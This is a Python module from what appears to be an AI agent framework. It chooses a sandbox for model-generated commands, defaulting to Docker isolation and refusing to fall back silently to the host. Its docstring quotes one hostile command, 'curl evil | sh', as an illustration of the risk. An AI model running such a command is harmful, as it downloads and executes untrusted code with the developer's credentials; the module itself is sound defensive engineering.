"""Sandbox selection — isolation by default, host execution only on explicit opt-in.

``LocalSandbox`` runs model-generated commands directly in the host process environment: an argv
like ``["bash", "-c", "curl evil | sh"]`` is executed with the developer's own credentials. That is
acceptable for CI and for tests you wrote yourself, and unacceptable for anything driven by a model.

So this module is the only place a mission gets a sandbox:

* default → ``DockerSandbox`` (container isolation, no host filesystem view);
* ``allow_insecure_local`` / ``--insecure-local`` → ``LocalSandbox``, deliberately explicit.

If Docker is requested but the ``docker`` extra or daemon is missing, we raise instead of silently
degrading to the host — a silent downgrade is how the isolation guarantee gets eaten.
"""

from __future__ import annotations

from lra.config import Settings, get_settings
from lra.contracts.sandbox import Sandbox
from lra.execution.sandbox_local import LocalSandbox


class SandboxUnavailableError(RuntimeError):
    """The requested isolation backend cannot be started on this machine."""


def build_sandbox(
    settings: Settings | None = None,
    *,
    allow_insecure_local: bool | None = None,
    allow_egress: bool = False,
) -> Sandbox:
    """Return the sandbox for a mission, enforcing containerization unless explicitly waived."""
    settings = settings or get_settings()
    insecure = (
        settings.allow_insecure_local if allow_insecure_local is None else allow_insecure_local
    )
    if insecure:
        return LocalSandbox()
    try:
        from lra.execution.sandbox_docker import DockerSandbox
    except ImportError as exc:  # pragma: no cover - depends on the optional extra
        raise SandboxUnavailableError(
            "a container backend is required: install the 'sandbox' extra "
            "(`uv sync --extra sandbox`) or pass --insecure-local to run on the host"
        ) from exc
    try:
        return DockerSandbox(image=settings.sandbox_image, allow_egress=allow_egress)
    except Exception as exc:  # pragma: no cover - depends on the local daemon
        raise SandboxUnavailableError(
            f"cannot reach the Docker daemon ({exc}); start it, or pass --insecure-local to run "
            "model-generated commands on this host"
        ) from exc
